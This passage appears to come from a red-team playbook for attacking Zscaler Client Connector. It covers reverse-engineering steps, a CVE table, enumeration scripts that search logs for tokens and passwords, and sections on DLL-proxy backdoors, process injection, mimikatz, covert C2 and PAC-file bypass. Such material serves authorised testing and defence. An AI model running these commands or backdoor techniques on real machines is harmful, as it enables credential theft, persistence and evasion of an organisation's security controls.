# Capture command (CLI):
procmon /accepteula /backingfile C:\Analysis\zscaler_activity.pml /quiet

# Wait for data collection...
# Then analyze with GUI or:
procmon /openlog C:\Analysis\zscaler_activity.pml /saveas C:\Analysis\zscaler_activity.csv

# === Step 8: API Monitor ===
# Hook ZSAService.exe with API Monitor
# Monitor categories:
#   - Cryptography
#   - Registry
#   - Network
#   - Named Pipes
#   - Security and Identity
#   - Process and Thread
# Look for:
#   - Plaintext credentials in API parameters
#   - Crypto key material
#   - Registry queries for sensitive data
#   - Network connections and data

# === Step 9: Network Traffic Analysis ===
# Wireshark capture on VM
# Filter: ip.addr == <known_zscaler_ips>
# Look for:
#   - TLS Client Hello → SNI values
#   - DNS queries → What does ZCC resolve?
#   - Non-TLS traffic → Any plaintext?
#   - Certificate exchange → Extract and analyze
#   - TLS version and cipher suites → Any weak options?

# Extract TLS certificates from pcap:
tshark -r capture.pcap -Y "tls.handshake.certificates" \
    -T fields -e tls.handshake.certificate > certs.txt

# === Step 10: Runtime Debugging ===
# CAUTION: Debugging Zscaler services may trigger tamper protection

# x64dbg: Attach to ZSAService.exe (requires SYSTEM privileges)
# Use PsExec to launch debugger as SYSTEM:
PsExec.exe -sid x64dbg.exe

# Set breakpoints on:
#   - Certificate validation functions
#   - RPC dispatch functions
#   - Configuration read functions
#   - Password check functions
#   - Update download functions

# WinDbg for kernel driver analysis:
# livekd or WinDbg Preview → Kernel Debug → Local
# !drvobj ZscalerFilter
# !devobj <device_object>
```

### What to Look For (Checklist)

```
REVERSE ENGINEERING CHECKLIST
═════════════════════════════

□ Hardcoded credentials or API keys
  - Strings: "admin", "password", "apikey", "secret", "default"
  - Base64-encoded blobs (decode and check)
  - Hex-encoded keys (look for 32/64 character hex strings)

□ Encryption keys or weak crypto
  - Static encryption keys in binary
  - Weak algorithms (DES, RC4, MD5 for auth)
  - Predictable IVs or nonces
  - Key derivation from predictable inputs

□ Debug/diagnostic endpoints
  - Strings: "debug", "diagnostic", "test", "dev", "staging"
  - HTTP endpoints with debug routes
  - Command-line flags: --debug, --verbose, --test
  - Environment variables: DEBUG=1, ZSCALER_DEBUG

□ Hidden command-line flags
  - Parse main() argument handling in Ghidra
  - Look for strcmp/strncmp with flag strings
  - Strings: "--", "-", "help", "usage"

□ Undocumented IPC interfaces
  - Named pipes not documented
  - Unix domain sockets (Linux/macOS)
  - Local TCP/UDP ports
  - Shared memory segments

□ Bypass commands or maintenance modes
  - Strings: "bypass", "maintenance", "override", "disable", "skip"
  - Special RPC commands
  - Configuration flags that disable security features
  - Environment variables that change behavior

□ Certificate validation weaknesses
  - Custom TLS verification callbacks
  - Functions that return TRUE unconditionally
  - SSL_CTX_set_verify with permissive mode
  - curl_easy_setopt with CURLOPT_SSL_VERIFYPEER=0

□ Memory-resident secrets
  - Tokens stored in global variables
  - Passwords in heap-allocated strings
  - Keys not zeroed after use
  - Crash dumps containing secrets
```

### Specific Strings to Search For

```bash
# === High-Value String Patterns ===

# Authentication and credentials
"password" "passwd" "pwd" "credential" "secret" "token"
"Bearer " "Basic " "Authorization:" "X-API-Key"
"apikey" "api_key" "API_KEY" "client_secret" "client_id"

# Zscaler-specific
"zscaler.net" "zscalerone" "zscalertwo" "zscalerthree" "zscloud"
"zsapi" "obfuscateApiKey" "ZscalerRootCA"
"enrollmentToken" "deviceToken" "cloudToken"
"TrustedNetwork" "ForwardingProfile" "strictEnforcement"
"PERFORM_APP_REVERT" "DUMP_LOGS" "CHANGE_ZIA_STATE" "CHANGE_ZPA_STATE"
"PasswordCheck" "IfCallbackFn" "sendZSATrayManagerCommand"
"revertzcc" "RevertZcc"

# Crypto and certificates
"-----BEGIN" "-----END" "CERTIFICATE" "PRIVATE KEY" "RSA"
"AES" "SHA256" "HMAC" "CryptProtectData" "CryptUnprotectData"
"CALG_" "CERT_" "WinVerifyTrust"

# Debug and diagnostics
"debug" "DEBUG" "verbose" "VERBOSE" "trace" "TRACE"
"test" "TEST" "staging" "STAGING" "dev" "DEV"
"dump" "DUMP" "diagnostic" "DIAGNOSTIC"

# Network and IPC
"pipe" "PIPE" "\\.\pipe\" "socket" "localhost" "127.0.0.1"
"0.0.0.0" "RPC" "rpc" "CreateNamedPipe" "ConnectNamedPipe"
"SECURITY_LOCAL_SYSTEM_RID" "SID" "Authenticode"

# URLs and endpoints
"http://" "https://" "ws://" "wss://" "ftp://"
"/api/" "/v1/" "/admin/" "/config/" "/update/"
"gateway" "mobile" "pac" "admin" "scim"

# File paths
"ProgramData" "Zscaler" "config" "log" "cert"
"RevertZcc" "ZSAService" "ZSATray" "ZSATunnel"
```

### Network Traffic Analysis

```bash
# === Capture ZCC Network Traffic ===

# Windows: Use Wireshark or tshark
tshark -i "Ethernet" -f "host <zscaler_zen_ip>" -w C:\Analysis\zscaler_traffic.pcap

# Alternative: netsh trace (built-in)
netsh trace start capture=yes tracefile=C:\Analysis\zscaler.etl
# ... wait ...
netsh trace stop
# Convert: netsh trace convert input=C:\Analysis\zscaler.etl output=C:\Analysis\zscaler.pcap

# === What ZCC Talks To ===
# 1. Zscaler Enforcement Nodes (ZENs)
#    - Primary ZEN: <org>.<cloud>.net:443 (HTTPS tunnel)
#    - Secondary ZENs (failover)
#    - IPs typically in 165.225.0.0/16, 104.129.192.0/20, 136.226.0.0/16
#
# 2. Authentication endpoints
#    - IdP SSO endpoints (Okta, Azure AD, etc.)
#    - Zscaler mobile portal: mobile.<cloud>.net
#
# 3. Update servers
#    - update.<cloud>.net or gateway.<cloud>.net
#
# 4. PAC file retrieval
#    - pac.<cloud>.net/<org>/proxy.pac
#
# 5. Certificate validation (OCSP, CRL)
#    - OCSP responders for Zscaler certificates
#
# 6. Telemetry/ZDX data
#    - ZDX endpoints for performance data

# === Intercepting ZCC Traffic ===
# Challenge: ZCC likely uses certificate pinning
# Approach:
#   1. Set up mitmproxy on the analysis VM
#   2. Route ZCC traffic through mitmproxy
#   3. Observe whether cert pinning blocks the interception
#   4. If blocked → Need to patch cert validation in ZCC binary
#   5. If not blocked → Capture all API calls, tokens, etc.

# mitmproxy setup:
mitmproxy --mode transparent --listen-port 8080
# Route traffic: iptables -t nat -A OUTPUT -p tcp --dport 443 -j REDIRECT --to-port 8080

# === Analyze Captured Traffic ===
# DNS queries made by ZCC:
tshark -r zscaler_traffic.pcap -Y "dns.qry.name" -T fields -e dns.qry.name | sort -u

# TLS SNI values:
tshark -r zscaler_traffic.pcap -Y "tls.handshake.extensions_server_name" \
    -T fields -e tls.handshake.extensions_server_name | sort -u

# HTTP requests (if any unencrypted):
tshark -r zscaler_traffic.pcap -Y "http.request" \
    -T fields -e http.host -e http.request.method -e http.request.uri

# Certificate details:
tshark -r zscaler_traffic.pcap -Y "tls.handshake.certificate" \
    -T fields -e x509sat.uTF8String -e x509ce.dNSName
```

---

## Known CVEs and Historical Vulnerabilities

### Comprehensive CVE Table

| CVE ID | Year | Affected Versions | Platform | Type | CVSS | Description | Exploit Avail. |
|--------|------|-------------------|----------|------|------|-------------|----------------|
| CVE-2020-11635 | 2020 | < 2.1.2.105 | Windows | Privilege Escalation | 7.8 | RPC validation bypass — arbitrary RPC calls to SYSTEM service, no caller validation | PoC available |
| CVE-2021-26735 | 2021 | < 3.6 | Windows | Privilege Escalation | 7.8 | Local privilege escalation via installer | Limited |
| CVE-2021-26736 | 2021 | < 3.6 | Windows | Privilege Escalation | 7.8 | DLL hijacking in installer | Limited |
| CVE-2021-26737 | 2021 | < 3.6 | macOS | Privilege Escalation | 7.8 | Local privilege escalation | Limited |
| CVE-2023-28796 | 2023 | < 3.9 | Windows | Bypass | 6.5 | Insufficient verification of Zscaler processes | Limited |
| CVE-2023-28797 | 2023 | < 3.9 | Windows | Privilege Escalation | 7.8 | Installer DLL hijacking | Limited |
| CVE-2023-28802 | 2023 | < 4.2 | Windows | Bypass | 6.5 | Disable ZIA/ZPA from Machine Tunnel diagnostics without password | PoC available |
| CVE-2023-28805 | 2023 | < 1.4.0.105 | Linux | Privilege Escalation | 7.8 | Improper input validation allows privilege escalation | Limited |
| CVE-2023-41969 | 2023 | < 4.2 Patch 1 | Windows | Arbitrary File Delete | 5.5 | ZSATrayManager arbitrary file deletion as SYSTEM | PoC available |
| CVE-2023-41972 | 2023 | < 4.2 Patch 1 | Windows | Auth Bypass | 7.8 | Revert password check incorrect type validation — bypass password check using wrong pwdType | PoC available |
| CVE-2023-41973 | 2023 | < 4.2 Patch 1 | Windows | Code Execution | 8.8 | Arbitrary code execution via RPC cache collision + path traversal in PERFORM_APP_REVERT | PoC available |
| CVE-2024-23456 | 2024 | Multiple | Windows | Privilege Escalation | 7.8 | Autoupdater log file copy missing reparse point check — symlink attack for LPE | Limited |
| CVE-2024-23460 | 2024 | Multiple | Windows | Code Execution | 7.8 | Improper installation verification — binary replacement | Limited |
| CVE-2024-23461 | 2024 | Multiple | Windows | Info Disclosure | 5.5 | Information exposure through log files | Limited |

### Vulnerability Patterns and Recurring Weaknesses

```
RECURRING VULNERABILITY PATTERNS
═════════════════════════════════

1. RPC Validation Bypasses (CVE-2020-11635, CVE-2023-41973)
   ├── Pattern: SYSTEM-level RPC service accepts calls from user-context process
   ├── Weakness: Caller validation relies on caching, PID checks, or Authenticode
   ├── Recurring: FNV-1a hash collisions, PID reuse, cache grooming
   └── What to check: Any new RPC commands? Is cache still groomable? New validation logic?

2. DLL Hijacking / Binary Replacement (CVE-2021-26736, CVE-2023-28797, CVE-2024-23460)
   ├── Pattern: Installer or service loads DLLs from writable/predictable locations
   ├── Weakness: Missing or bypassable Authenticode verification on loaded DLLs
   ├── Recurring: Each version may introduce new DLL dependencies
   └── What to check: New DLLs? New search paths? Installer temp directory permissions?

3. Password/Authentication Bypass (CVE-2023-41972, CVE-2023-28802)
   ├── Pattern: Administrative functions protected by password, but validation is flawed
   ├── Weakness: Type confusion in password type parameter, or debug/diagnostic bypass
   ├── Recurring: New features may add new password-protected functions with same flaws
   └── What to check: New RPC commands? New password-protected features? Same validation logic?

4. File Operation Race Conditions (CVE-2023-41969, CVE-2024-23456)
   ├── Pattern: SYSTEM service performs file operations in user-accessible directories
   ├── Weakness: Missing TOCTOU checks, reparse point/symlink follow
   ├── Recurring: Log rotation, update staging, temp file creation
   └── What to check: Any file operations in C:\ProgramData? Symlink following in file copy?

5. Input Validation Failures (CVE-2023-28805, CVE-2023-41973)
   ├── Pattern: User-controlled input reaches privileged operations without sanitization
   ├── Weakness: Path traversal, command injection, type confusion
   ├── Recurring: New features accepting user input routed through RPC
   └── What to check: New RPC command parameters? Path concatenation? Command execution?

6. Information Disclosure via Logs (CVE-2024-23461)
   ├── Pattern: Sensitive data written to log files readable by non-admin users
   ├── Weakness: Tokens, credentials, internal URLs in plaintext logs
   ├── Recurring: New features may log sensitive data
   └── What to check: Log file permissions? New log entries containing tokens?
```

### Version-Based Testing Guide

```
Based on discovered version, prioritize testing:

Version < 2.1.2.105:
  └── CVE-2020-11635: No RPC validation at all → Trivial SYSTEM privesc

Version < 3.6:
  ├── CVE-2021-26735/26736/26737: Installer-based privesc
  └── All pre-2.1.2.105 issues may partially apply

Version < 3.9:
  ├── CVE-2023-28796/28797: Process verification bypass, installer DLL hijack
  └── Previous CVEs

Version < 4.2:
  ├── CVE-2023-28802: Diagnostics bypass (disable ZIA/ZPA without password)
  └── Previous CVEs

Version < 4.2 Patch 1:
  ├── CVE-2023-41969: Arbitrary file deletion as SYSTEM
  ├── CVE-2023-41972: Password check type confusion
  ├── CVE-2023-41973: RPC cache collision → SYSTEM code execution (FULL CHAIN)
  └── Previous CVEs

Version >= 4.2 Patch 1 (current):
  ├── Test for NEW variants of above patterns
  ├── Check for CVE-2024-23456 (autoupdater reparse point)
  ├── Check for CVE-2024-23460 (installation verification)
  ├── Run full DLL hijacking analysis (new DLLs may be added)
  ├── Run full RPC command enumeration (new commands may be added)
  ├── Run log file analysis (new features may log sensitive data)
  └── Run file operation analysis (new TOCTOU opportunities)
```

---

## Persistence and Backdoor Opportunities

### DLL Hooking for Credential Interception

```c
// === Concept: Hook ZSATray's authentication functions ===
// ZSATray is a .NET application — use CLR hooking or AppDomain hijacking
//
// Method 1: .NET Assembly Injection
// - Use Inject-Assembly or similar to load managed DLL into ZSATray
// - Hook authentication event handlers
// - Capture IdP credentials as they flow through ZSATray
//
// Method 2: Native API Hooking
// - Hook SSL_write/SSL_read in libssl
// - Capture plaintext traffic before encryption
// - Requires: Admin/SYSTEM access to inject into Zscaler processes
//
// Method 3: AppInit_DLLs (legacy, may be blocked by Secure Boot)
// - HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs
// - Set to path of hook DLL → Loaded into all processes
// - Very noisy, but captures everything

// Practical approach: API Monitor for PoC, then implement specific hooks
```

```powershell
# === DLL Proxying ===
# Instead of replacing a Zscaler DLL, create a proxy DLL that:
# 1. Forwards all original exports to the real DLL
# 2. Adds hooking/logging/backdoor code
# 3. Appears identical to the original from an export perspective

# Tools:
# - DLL Export Viewer → List all exports from target DLL
# - SharpDLLProxy → Generate proxy DLL template
# - Or manually: write a DLL that LoadLibrary's the real DLL and forwards exports

# Example workflow:
# 1. Copy original: copy ZSATrayHelper.dll ZSATrayHelper_orig.dll
# 2. Generate proxy: SharpDLLProxy.exe --target ZSATrayHelper.dll --output ZSATrayHelper_proxy.dll
# 3. Add your hooks to the proxy source code
# 4. Compile and rename: ZSATrayHelper_proxy.dll → ZSATrayHelper.dll
# 5. Place in Zscaler directory (requires admin)
# 6. On next service restart → Your code executes in Zscaler process context
```

### Process Injection into Zscaler

```powershell
# === Inject into ZSAService.exe (SYSTEM process) ===
# Requires: Already have SYSTEM access (to inject into SYSTEM process)
# Purpose: Maintain persistence, capture traffic, covert C2

# Method 1: CreateRemoteThread (classic injection)
# Method 2: Process hollowing
# Method 3: APC injection
# Method 4: Thread hijacking

# Why inject into Zscaler specifically:
# 1. Process is always running (auto-restart on crash)
# 2. Runs as SYSTEM (highest privileges)
# 3. Has network access that bypasses local firewall rules
# 4. Communicates with Zscaler cloud (can blend C2 traffic)
# 5. Endpoint security may whitelist Zscaler processes

# Detection considerations:
# - EDR may monitor Zscaler processes specifically
# - Anti-tampering may prevent injection
# - Integrity checking may detect modified memory

# Tools:
# - meterpreter migrate
# - Cobalt Strike inject/shinject
# - Custom loader using NtCreateThreadEx
```

### Abusing Zscaler's SYSTEM Access

```powershell
# === If you can execute code as Zscaler services ===
# (via DLL hijack, service replacement, RPC exploit)

# 1. Full SYSTEM access — do anything:
#    - Dump credentials (mimikatz)
#    - Access all files
#    - Modify security policies
#    - Install rootkit

# 2. Abuse Zscaler's network position:
#    - ZCC has privileged network access (may bypass local firewall)
#    - Use ZCC's existing connection to Zscaler cloud as cover
#    - Route your C2 traffic alongside Zscaler traffic

# 3. Persistent access via Zscaler:
#    - Add your CA to trust store (ZCC manages certs)
#    - Modify ZCC config to create bypass for your C2 domain
#    - Add scheduled task under Zscaler's identity
#    - Create Windows service that depends on ZSAService (auto-starts with it)

# 4. Steal Zscaler enrollment:
#    - Extract device enrollment token
#    - Clone enrollment to another device
#    - Access Zscaler-protected resources from external device
```

### Using Zscaler as Covert Channel

```powershell
# === Concept: Embed C2 in Zscaler's legitimate traffic ===

# 1. DNS-based covert channel via Zscaler DNS:
#    - ZCC resolves DNS through Zscaler infrastructure
#    - Your DNS C2 queries blend with legitimate DNS traffic
#    - Zscaler's DNS traffic is expected/whitelisted

# 2. HTTPS covert channel via Zscaler tunnel:
#    - All HTTPS traffic goes through Zscaler
#    - Your C2 HTTPS traffic is indistinguishable from browsing
#    - Even SSL inspection sees "normal" HTTPS requests to your C2 domain

# 3. Telemetry piggyback (advanced):
#    - If ZDX (Zscaler Digital Experience) is deployed
#    - ZDX sends regular telemetry to Zscaler cloud
#    - Inject data into telemetry payload
#    - Very difficult to detect (appears as Zscaler's own traffic)

# 4. PAC file modification for selective bypass:
#    - Modify cached/local PAC file
#    - Add DIRECT return for C2 domain
#    - C2 traffic bypasses Zscaler inspection entirely
#    - If PAC is periodically refreshed, re-modify on each refresh
```

---

## Appendix A: Quick Reference Command Cheat Sheet

### Windows Enumeration (Copy-Paste Ready)

```powershell
# ============================================================
# ZSCALER WINDOWS QUICK ENUMERATION SCRIPT
# Run from PowerShell (elevated preferred)
# ============================================================

Write-Host "=== ZSCALER CLIENT CONNECTOR ENUMERATION ===" -ForegroundColor Cyan
Write-Host ""

# Version and installation
Write-Host "[*] Version and Installation:" -ForegroundColor Yellow
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" 2>$null
Write-Host ""

# Services
Write-Host "[*] Zscaler Services:" -ForegroundColor Yellow
Get-Service | Where-Object { $_.Name -like "*ZSA*" -or $_.DisplayName -like "*Zscaler*" } | Format-Table Name, DisplayName, Status, StartType -AutoSize
Write-Host ""

# Processes
Write-Host "[*] Zscaler Processes:" -ForegroundColor Yellow
Get-Process | Where-Object { $_.Name -like "*ZSA*" -or $_.Name -like "*Zscaler*" } | Format-Table Id, ProcessName, Path -AutoSize
Write-Host ""

# Service permissions
Write-Host "[*] Service Permissions:" -ForegroundColor Yellow
foreach ($svc in @("ZSAService","ZSATunnel","ZSAUpdater")) {
    Write-Host "  $svc :" -ForegroundColor Gray
    sc.exe sdshow $svc 2>$null
}
Write-Host ""

# File permissions
Write-Host "[*] Installation Directory Permissions:" -ForegroundColor Yellow
icacls "C:\Program Files\Zscaler\" 2>$null
Write-Host ""

# Log file permissions
Write-Host "[*] Log File Permissions:" -ForegroundColor Yellow
icacls "C:\ProgramData\Zscaler\*.log" 2>$null
Write-Host ""

# Certificates
Write-Host "[*] Zscaler Certificates in Root Store:" -ForegroundColor Yellow
Get-ChildItem -Path Cert:\LocalMachine\Root | Where-Object { $_.Subject -like "*Zscaler*" -or $_.Issuer -like "*Zscaler*" } | Format-Table Subject, Thumbprint, NotAfter -AutoSize
Write-Host ""

# Registry dump
Write-Host "[*] Full Registry Configuration:" -ForegroundColor Yellow
reg query "HKLM\SOFTWARE\Zscaler Inc." /s 2>$null
Write-Host ""

# Proxy settings
Write-Host "[*] Proxy Settings:" -ForegroundColor Yellow
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v AutoConfigURL 2>$null
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v ProxyEnable 2>$null
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v ProxyServer 2>$null
netsh winhttp show proxy
Write-Host ""

# Drivers
Write-Host "[*] Zscaler Drivers:" -ForegroundColor Yellow
driverquery /v 2>$null | findstr -i "zscaler"
fltmc instances 2>$null | findstr -i "zscaler"
Write-Host ""

# Named pipes
Write-Host "[*] Zscaler Named Pipes:" -ForegroundColor Yellow
try {
    [System.IO.Directory]::GetFiles("\\.\pipe\") | Where-Object { $_ -match "zscaler|zsa" }
} catch { Write-Host "  (Unable to enumerate pipes)" }
Write-Host ""

# Sensitive data in logs
Write-Host "[*] Searching Logs for Tokens/Keys:" -ForegroundColor Yellow
findstr /si "eyJ\|Bearer\|token\|apikey" C:\ProgramData\Zscaler\*.log 2>$null | Select-Object -First 20
Write-Host ""

# Credential Manager
Write-Host "[*] Credential Manager (Zscaler entries):" -ForegroundColor Yellow
cmdkey /list 2>$null | findstr -i "zscaler"
Write-Host ""

Write-Host "=== ENUMERATION COMPLETE ===" -ForegroundColor Cyan
```

### macOS Enumeration (Copy-Paste Ready)

```bash
#!/bin/bash
# ============================================================
# ZSCALER macOS QUICK ENUMERATION SCRIPT
# ============================================================

echo "=== ZSCALER CLIENT CONNECTOR ENUMERATION (macOS) ==="
echo ""

echo "[*] Zscaler Processes:"
ps aux | grep -i zscaler | grep -v grep
echo ""

echo "[*] LaunchDaemons:"
ls -la /Library/LaunchDaemons/com.zscaler.* 2>/dev/null
echo ""

echo "[*] LaunchAgents:"
ls -la /Library/LaunchAgents/com.zscaler.* 2>/dev/null
ls -la ~/Library/LaunchAgents/com.zscaler.* 2>/dev/null
echo ""

echo "[*] Application Info:"
plutil -p /Applications/Zscaler/Zscaler.app/Contents/Info.plist 2>/dev/null | grep -E "CFBundle(Short)?Version"
echo ""

echo "[*] System Extensions:"
systemextensionsctl list 2>/dev/null | grep -i zscaler
echo ""

echo "[*] Keychain Certificates:"
security find-certificate -a -c "Zscaler" /Library/Keychains/System.keychain 2>/dev/null | head -20
echo ""

echo "[*] MDM Profiles:"
profiles list -all 2>/dev/null | grep -i zscaler
echo ""

echo "[*] Binary Permissions:"
ls -la /Library/Application\ Support/Zscaler/ 2>/dev/null
echo ""

echo "[*] Log Files:"
ls -la /Library/Application\ Support/Zscaler/logs/ 2>/dev/null
echo ""

echo "[*] Log Content (last 20 sensitive lines):"
grep -i "token\|password\|key\|secret\|error" /Library/Application\ Support/Zscaler/logs/*.log 2>/dev/null | tail -20
echo ""

echo "=== ENUMERATION COMPLETE ==="
```

### Linux Enumeration (Copy-Paste Ready)

```bash
#!/bin/bash
# ============================================================
# ZSCALER LINUX QUICK ENUMERATION SCRIPT
# ============================================================

echo "=== ZSCALER CLIENT CONNECTOR ENUMERATION (Linux) ==="
echo ""

echo "[*] Zscaler Services:"
systemctl list-units | grep -i zscaler
systemctl status zscaler.service 2>/dev/null
echo ""

echo "[*] Zscaler Processes:"
ps aux | grep -i zscaler | grep -v grep
echo ""

echo "[*] Package Info:"
dpkg -l 2>/dev/null | grep -i zscaler
rpm -qa 2>/dev/null | grep -i zscaler
echo ""

echo "[*] Binary Locations:"
find /opt/zscaler/ -type f 2>/dev/null | head -30
echo ""

echo "[*] File Permissions:"
ls -laR /opt/zscaler/ 2>/dev/null | head -30
echo ""

echo "[*] SUID/SGID Binaries:"
find /opt/zscaler/ -perm -4000 -o -perm -2000 2>/dev/null
echo ""

echo "[*] File Capabilities:"
getcap /opt/zscaler/bin/* 2>/dev/null
echo ""

echo "[*] Configuration Files:"
cat /opt/zscaler/etc/zscaler.conf 2>/dev/null | head -30
echo ""

echo "[*] iptables/nftables Rules:"
iptables -L -n 2>/dev/null | grep -i zscaler
nft list ruleset 2>/dev/null | grep -i zscaler
echo ""

echo "[*] Log Files:"
ls -la /opt/zscaler/log/ 2>/dev/null
echo ""

echo "[*] Sensitive Data in Logs:"
grep -i "token\|password\|key\|secret\|error\|fail" /opt/zscaler/log/*.log 2>/dev/null | tail -20
echo ""

echo "[*] Library Dependencies:"
ldd /opt/zscaler/bin/zscaler 2>/dev/null
echo ""

echo "[*] RPATH/RUNPATH:"
readelf -d /opt/zscaler/bin/zscaler 2>/dev/null | grep -E "RPATH|RUNPATH"
echo ""

echo "=== ENUMERATION COMPLETE ==="
```

---

## Appendix B: Decision Tree Coverage Matrix

Use this matrix to track testing progress. Check off each technique ID as tested.

```
COVERAGE TRACKING
═════════════════

Phase 1: Reconnaissance
□ RECON-01  PAC file retrieval and analysis
□ RECON-02  Zscaler cloud instance identification
□ RECON-03  Certificate/SSL inspection analysis
□ RECON-04  Forwarding profile enumeration
□ RECON-05  Network traffic analysis
□ RECON-06  GRE/IPSec tunnel analysis
□ RECON-07  Proxy chain analysis

Phase 2: ZIA Bypass
□ ZIA-SSL-01  Certificate pinning bypass
□ ZIA-SSL-02  Bypassed category exploitation
□ ZIA-SSL-03  TLS 1.3 ESNI/ECH bypass
□ ZIA-SSL-04  QUIC/HTTP3 bypass
□ ZIA-SSL-05  IP-literal connection bypass
□ ZIA-SSL-06  Non-standard port bypass
□ ZIA-SSL-07  Client certificate auth bypass
□ ZIA-SSL-08  Custom protocol over TLS bypass
□ ZIA-SSL-09  IPv6 bypass
□ ZIA-SSL-10  WebSocket upgrade bypass
□ ZIA-PAC-01  PAC DIRECT exceptions
□ ZIA-PAC-02  PAC file modification
□ ZIA-PAC-03  PAC failopen exploitation
□ ZIA-PAC-04  Browser proxy override
□ ZIA-PAC-05  WPAD hijacking
□ ZIA-PAC-06  PAC race condition
□ ZIA-PROTO-01 DNS tunneling
□ ZIA-PROTO-02 DNS over HTTPS tunneling
□ ZIA-PROTO-03 ICMP tunneling
□ ZIA-PROTO-04 WebSocket tunneling
□ ZIA-PROTO-05 SSH tunneling
□ ZIA-PROTO-06 Allowed protocol tunneling
□ ZIA-PROTO-07 Cloud service tunnel bypass
□ ZIA-PROTO-08 Protocol smuggling
□ ZIA-PROTO-09 Split tunnel exploitation
□ ZIA-CC-01  Disable ZCC service
□ ZIA-CC-02  Tamper protection bypass
□ ZIA-CC-03  Diagnostic/revert mode bypass
□ ZIA-CC-04  Network adapter manipulation
□ ZIA-CC-05  Trusted network detection spoof
□ ZIA-CC-06  Application exclusion abuse
□ ZIA-CC-07  ZCC cloud connection blocking
□ ZIA-CC-08  VM/container escape
□ ZIA-CAT-01 Category misclassification
□ ZIA-CAT-02 Cloud service subdomain abuse
□ ZIA-CAT-03 Domain fronting
□ ZIA-CAT-04 URL path evasion
□ ZIA-CAT-05 Newly registered domain
□ ZIA-CAT-06 Redirect chain abuse
□ ZIA-DLP-01 DLP fingerprinting
□ ZIA-DLP-02 Encoding bypass
□ ZIA-DLP-03 File type bypass
□ ZIA-DLP-04 Channel bypass
□ ZIA-DLP-05 Steganography
□ ZIA-DLP-06 Slow exfiltration

Phase 3: ZPA Bypass
□ ZPA-01  Application discovery
□ ZPA-02  Access policy bypass
□ ZPA-03  Posture check bypass
□ ZPA-04  Session/token attacks
□ ZPA-05  App Connector attacks
□ ZPA-06  ZPA lateral movement

Phase 4: Authentication Attacks
□ AUTH-01  Admin portal attacks
□ AUTH-02  SAML/SSO attacks
□ AUTH-03  API attacks
□ AUTH-04  SCIM provisioning attacks

Phase 5: C2 Establishment
□ C2-01  HTTPS via cloud service
□ C2-02  HTTPS via domain fronting
□ C2-03  HTTPS via redirectors
□ C2-04  DNS C2
□ C2-05  DoH C2
□ C2-06  WebSocket C2
□ C2-07  Cloud service API C2
□ C2-08  ICMP C2
□ C2-09  Encapsulated protocol C2
□ C2-10  Physical/out-of-band C2

Phase 6: Data Exfiltration
□ EXFIL-01 HTTPS exfiltration
□ EXFIL-02 Cloud storage exfiltration
□ EXFIL-03 DNS exfiltration
□ EXFIL-04 ICMP exfiltration
□ EXFIL-05 Email exfiltration
□ EXFIL-06 Steganographic exfiltration
□ EXFIL-07 Covert channel exfiltration
□ EXFIL-08 Physical exfiltration

Phase 7: Client-Side Attacks
□ CLIENT-01 Service enumeration
□ CLIENT-02 Known CVE exploitation
□ CLIENT-03 Service permission analysis
□ CLIENT-04 DLL hijacking
□ CLIENT-05 Named pipe analysis
□ CLIENT-06 RPC interface analysis
□ CLIENT-07 Credential/certificate extraction
□ CLIENT-08 Log file analysis
□ CLIENT-09 Configuration extraction
□ CLIENT-10 Update mechanism analysis

Phase 8: Post-Exploitation
□ POST-01  Persistence via Zscaler
□ POST-02  Lateral movement via ZPA
□ POST-03  Credential harvesting
□ POST-04  Covert channel via Zscaler
□ POST-05  Anti-forensics
```

---

## Appendix C: Tool Requirements

| Tool | Purpose | Platform | License | URL |
|------|---------|----------|---------|-----|
| Ghidra | Binary reverse engineering | All | Free (NSA) | ghidra-sre.org |
| IDA Free | Binary reverse engineering | Win/Linux/macOS | Free | hex-rays.com |
| dnSpy | .NET decompilation and debugging | Windows | Free | github.com/dnSpy/dnSpy |
| ILSpy | .NET decompilation | All (.NET) | Free | github.com/icsharpcode/ILSpy |
| x64dbg | Native debugging | Windows | Free | x64dbg.com |
| WinDbg | Kernel/user debugging | Windows | Free (MS) | MS Store |
| Process Monitor | File/registry/process monitoring | Windows | Free (MS) | sysinternals |
| Process Explorer | Process analysis | Windows | Free (MS) | sysinternals |
| AccessChk | Permission analysis | Windows | Free (MS) | sysinternals |
| Sigcheck | Signature verification | Windows | Free (MS) | sysinternals |
| PipeList | Named pipe enumeration | Windows | Free (MS) | sysinternals |
| ListDLLs | DLL enumeration per process | Windows | Free (MS) | sysinternals |
| Strings | String extraction | Windows | Free (MS) | sysinternals |
| RpcView | RPC interface analysis | Windows | Free | rpcview.org |
| API Monitor | API call monitoring | Windows | Free | rohitab.com |
| Wireshark | Network traffic analysis | All | Free | wireshark.org |
| mitmproxy | HTTPS interception | All | Free | mitmproxy.org |
| Burp Suite | Web proxy/interceptor | All | Free/Pro | portswigger.net |
| CFF Explorer | PE header analysis | Windows | Free | ntcore.com |
| PE-bear | PE analysis | All | Free | github.com/hasherezade/pe-bear |
| Frida | Dynamic instrumentation | All | Free | frida.re |
| SharpDLLProxy | DLL proxy generation | Windows | Free | github.com |
| ProcDump | Process memory dump | Windows | Free (MS) | sysinternals |
| mimikatz | Credential extraction | Windows | Free | github.com |
| Cobalt Strike | C2 framework | All | Commercial | cobaltstrike.com |
| Sliver | C2 framework | All | Free | github.com/BishopFox/sliver |
| Mythic | C2 framework | All | Free | github.com/its-a-feature/Mythic |
| iodine | DNS tunneling | Linux/macOS | Free | github.com |
| dnscat2 | DNS C2 | All | Free | github.com |
| chisel | TCP/SOCKS over HTTP tunnel | All | Free | github.com |
| ligolo-ng | Tunneling/pivoting | All | Free | github.com |

---

*End of document. This is a living reference — update with new CVEs, techniques, and findings as they emerge.*
